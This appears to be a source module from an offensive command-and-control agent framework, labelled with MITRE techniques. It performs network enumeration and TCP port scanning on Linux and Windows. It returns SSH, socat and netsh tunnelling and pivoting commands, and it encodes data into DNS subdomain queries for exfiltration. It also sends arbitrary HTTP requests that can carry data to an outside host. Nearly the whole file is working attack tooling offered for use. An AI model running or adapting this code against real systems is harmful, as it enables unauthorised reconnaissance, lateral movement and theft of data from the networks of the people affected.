#!/usr/bin/env python3
"""
Module: Command & Control / Network
MITRE: T1071 (Application Layer Protocol), T1090 (Proxy), T1572 (Protocol Tunneling)
"""
import os
import platform
import subprocess
import json
import socket
import ssl
import base64
import urllib.request
import urllib.parse
from typing import Dict, Any, List

from agent_base import Module, ModuleResult


class C2Module(Module):
    name = "c2net"
    description = "C2 network operations: proxy, tunnel, port forward, DNS exfil, HTTP/SOCKS proxy"
    mitre_techniques = ["T1071", "T1090", "T1572", "T1095", "T1573"]
    requires_admin = False
    platform = ["linux", "windows"]

    async def run(self, agent, params: Dict[str, Any] = None) -> ModuleResult:
        params = params or {}
        action = params.get("action", "enum")
        target = params.get("target", "")
        port = params.get("port", 0)
        local_port = params.get("local_port", 0)

        results = {}

        try:
            if platform.system().lower() == "linux":
                if action == "enum":
                    results = await self._enum_network()
                elif action == "portscan":
                    results = await self._port_scan(target, params.get("ports", "1-1000"))
                elif action == "proxy":
                    results = await self._start_proxy(params)
                elif action == "tunnel":
                    results = await self._start_tunnel(target, port, local_port)
                elif action == "dns_exfil":
                    results = await self._dns_exfil(params)
                elif action == "http_request":
                    results = await self._http_request(params)
                else:
                    results = {"error": f"Unknown action: {action}"}

            elif platform.system().lower() == "windows":
                if action == "enum":
                    results = await self._enum_network_windows()
                elif action == "portscan":
                    results = await self._port_scan_windows(target, params.get("ports", "1-1000"))
                elif action == "proxy":
                    results = await self._start_proxy_windows(params)
                elif action == "tunnel":
                    results = await self._start_tunnel_windows(target, port, local_port)
                else:
                    results = {"error": f"Unknown action: {action}"}

            return ModuleResult(
                module=self.name,
                success=True,
                output=results,
                mitre_techniques=self.mitre_techniques
            )

        except Exception as e:
            return ModuleResult(
                module=self.name,
                success=False,
                error=str(e)
            )

    # ==================== LINUX ====================

    async def _enum_network(self) -> Dict[str, Any]:
        """Enumerate network configuration and connections."""
        results = {
            "interfaces": {},
            "connections": [],
            "listening_ports": [],
            "routing_table": [],
            "dns_servers": [],
            "arp_table": [],
        }

        import psutil

        # Interfaces
        interfaces = psutil.net_if_addrs()
        for iface, addrs in interfaces.items():
            results["interfaces"][iface] = []
            for addr in addrs:
                results["interfaces"][iface].append({
                    "family": str(addr.family),
                    "address": addr.address,
                    "netmask": addr.netmask,
                    "broadcast": addr.broadcast,
                })

        # Connections
        conns = psutil.net_connections(kind="inet")
        for conn in conns:
            results["connections"].append({
                "fd": conn.fd,
                "family": str(conn.family),
                "type": str(conn.type),
                "laddr": f"{conn.laddr.ip}:{conn.laddr.port}" if conn.laddr else None,
                "raddr": f"{conn.raddr.ip}:{conn.raddr.port}" if conn.raddr else None,
                "status": conn.status,
                "pid": conn.pid,
            })

        # Listening ports
        for conn in conns:
            if conn.status == "LISTEN" and conn.laddr:
                results["listening_ports"].append({
                    "port": conn.laddr.port,
                    "ip": conn.laddr.ip,
                    "pid": conn.pid,
                })

        # Routing table
        try:
            with open("/proc/net/route", "r") as f:
                next(f)
                for line in f:
                    parts = line.strip().split()
                    if len(parts) >= 11:
                        results["routing_table"].append({
                            "interface": parts[0],
                            "destination": parts[1],
                            "gateway": parts[2],
                            "flags": parts[3],
                            "mask": parts[7],
                        })
        except Exception:
            pass

        # DNS servers
        try:
            with open("/etc/resolv.conf", "r") as f:
                for line in f:
                    if line.startswith("nameserver"):
                        results["dns_servers"].append(line.split()[1])
        except Exception:
            pass

        # ARP table
        try:
            with open("/proc/net/arp", "r") as f:
                next(f)
                for line in f:
                    parts = line.strip().split()
                    if len(parts) >= 6:
                        results["arp_table"].append({
                            "ip": parts[0],
                            "hw_type": parts[1],
                            "flags": parts[2],
                            "mac": parts[3],
                            "mask": parts[4],
                            "device": parts[5],
                        })
        except Exception:
            pass

        return results

    async def _port_scan(self, target: str, ports: str) -> Dict[str, Any]:
        """Simple TCP port scan."""
        results = {"target": target, "open_ports": []}

        if not target:
            return {"error": "No target specified"}

        # Parse port range
        port_list = []
        for part in ports.split(","):
            if "-" in part:
                start, end = map(int, part.split("-"))
                port_list.extend(range(start, end + 1))
            else:
                port_list.append(int(part))

        # Scan
        for port in port_list[:100]:  # Limit to 100 ports
            try:
                sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                sock.settimeout(1)
                result = sock.connect_ex((target, port))
                sock.close()
                if result == 0:
                    results["open_ports"].append(port)
            except Exception:
                pass

        return results

    async def _start_proxy(self, params: Dict[str, Any]) -> Dict[str, Any]:
        """Start SOCKS/HTTP proxy."""
        results = {"started": False, "type": params.get("type", "socks5"), "port": params.get("port", 1080)}

        proxy_type = params.get("type", "socks5")
        port = params.get("port", 1080)

        # This would typically spawn a subprocess running a proxy server
        # For now, return instructions
        results["note"] = "Proxy server should be started as separate process. Use: python3 -m socks5_server or ssh -D"
        results["example_commands"] = {
            "socks5_ssh": f"ssh -D {port} user@server",
            "http_proxy": f"python3 -m http.server {port}",
            "socat_tcp": f"socat TCP-LISTEN:{port},fork,reuseaddr TCP:target:port",
        }

        return results

    async def _start_tunnel(self, target: str, port: int, local_port: int) -> Dict[str, Any]:
        """Start SSH tunnel or port forward."""
        results = {"started": False, "target": target, "target_port": port, "local_port": local_port}

        if not target or not port or not local_port:
            return {"error": "target, port, and local_port required"}

        # SSH tunnel example
        results["ssh_command"] = f"ssh -L {local_port}:{target}:{port} user@jump_host"
        results["socat_command"] = f"socat TCP-LISTEN:{local_port},fork,reuseaddr TCP:{target}:{port}"
        results["note"] = "Run these commands in background to establish tunnel"

        return results

    async def _dns_exfil(self, params: Dict[str, Any]) -> Dict[str, Any]:
        """DNS exfiltration (placeholder - requires authoritative DNS server)."""
        results = {"note": "DNS exfiltration requires controlled authoritative DNS server. Use iodine, dnscat2, or custom implementation."}

        domain = params.get("domain", "")
        data = params.get("data", "")

        if not domain:
            return {"error": "Domain required for DNS exfil"}

        # Encode data in subdomain queries
        encoded = base64.b32encode(data.encode()).decode().lower().rstrip("=")
        chunks = [encoded[i:i+63] for i in range(0, len(encoded), 63)]

        queries = []
        for i, chunk in enumerate(chunks):
            queries.append(f"{i}.{chunk}.{domain}")

        results["queries"] = queries[:10]  # First 10
        results["total_chunks"] = len(chunks)

        return results

    async def _http_request(self, params: Dict[str, Any]) -> Dict[str, Any]:
        """Make HTTP request."""
        results = {}

        url = params.get("url", "")
        method = params.get("method", "GET")
        headers = params.get("headers", {})
        data = params.get("data", None)
        timeout = params.get("timeout", 10)

        if not url:
            return {"error": "URL required"}

        try:
            req = urllib.request.Request(url, method=method, headers=headers)
            if data:
                if isinstance(data, dict):
                    data = urllib.parse.urlencode(data).encode()
                elif isinstance(data, str):
                    data = data.encode()
                req.data = data

            with urllib.request.urlopen(req, timeout=timeout) as response:
                results["status"] = response.status
                results["headers"] = dict(response.headers)
                results["body"] = response.read().decode(errors='ignore')
        except Exception as e:
            results["error"] = str(e)

        return results

    # ==================== WINDOWS ====================

    async def _enum_network_windows(self) -> Dict[str, Any]:
        """Enumerate network on Windows."""
        results = {
            "interfaces": [],
            "connections": [],
            "listening_ports": [],
            "routing_table": [],
            "dns_servers": [],
            "arp_table": [],
        }

        try:
            import psutil

            # Interfaces
            interfaces = psutil.net_if_addrs()
            for iface, addrs in interfaces.items():
                iface_info = {"name": iface, "addresses": []}
                for addr in addrs:
                    iface_info["addresses"].append({
                        "family": str(addr.family),
                        "address": addr.address,
                        "netmask": addr.netmask,
                        "broadcast": addr.broadcast,
                    })
                results["interfaces"].append(iface_info)

            # Connections
            conns = psutil.net_connections(kind="inet")
            for conn in conns:
                results["connections"].append({
                    "fd": conn.fd,
                    "family": str(conn.family),
                    "type": str(conn.type),
                    "laddr": f"{conn.laddr.ip}:{conn.laddr.port}" if conn.laddr else None,
                    "raddr": f"{conn.raddr.ip}:{conn.raddr.port}" if conn.raddr else None,
                    "status": conn.status,
                    "pid": conn.pid,
                })

            # Listening
            for conn in conns:
                if conn.status == "LISTEN" and conn.laddr:
                    results["listening_ports"].append({
                        "port": conn.laddr.port,
                        "ip": conn.laddr.ip,
                        "pid": conn.pid,
                    })

        except Exception as e:
            results["error"] = str(e)

        # Route print
        try:
            output = subprocess.check_output(["route", "print"], stderr=subprocess.DEVNULL, text=True)
            results["routing_table_raw"] = output
        except Exception:
            pass

        # DNS
        try:
            output = subprocess.check_output(["ipconfig", "/all"], stderr=subprocess.DEVNULL, text=True)
            for line in output.split('\n'):
                if "DNS Servers" in line:
                    results["dns_servers"].append(line.split(":")[1].strip())
        except Exception:
            pass

        # ARP
        try:
            output = subprocess.check_output(["arp", "-a"], stderr=subprocess.DEVNULL, text=True)
            results["arp_table_raw"] = output
        except Exception:
            pass

        return results

    async def _port_scan_windows(self, target: str, ports: str) -> Dict[str, Any]:
        """Port scan on Windows."""
        return await self._port_scan(target, ports)

    async def _start_proxy_windows(self, params: Dict[str, Any]) -> Dict[str, Any]:
        """Start proxy on Windows."""
        results = {"started": False, "type": params.get("type", "socks5"), "port": params.get("port", 1080)}
        results["note"] = "Use: ssh -D {port} user@server, or install a SOCKS proxy like 'socks5-server' via pip"
        results["powershell_socat"] = f"socat TCP-LISTEN:{params.get('port', 1080)},fork,reuseaddr TCP:target:port"
        return results

    async def _start_tunnel_windows(self, target: str, port: int, local_port: int) -> Dict[str, Any]:
        """Start tunnel on Windows."""
        results = {"started": False, "target": target, "target_port": port, "local_port": local_port}
        if not target or not port or not local_port:
            return {"error": "target, port, and local_port required"}

        results["ssh_command"] = f"ssh -L {local_port}:{target}:{port} user@jump_host"
        results["netsh_command"] = f"netsh interface portproxy add v4tov4 listenport={local_port} listenaddress=0.0.0.0 connectport={port} connectaddress={target}"
        results["note"] = "netsh portproxy requires admin. SSH tunnel works as user."
        return results


# Export for auto-loading
module = C2Module()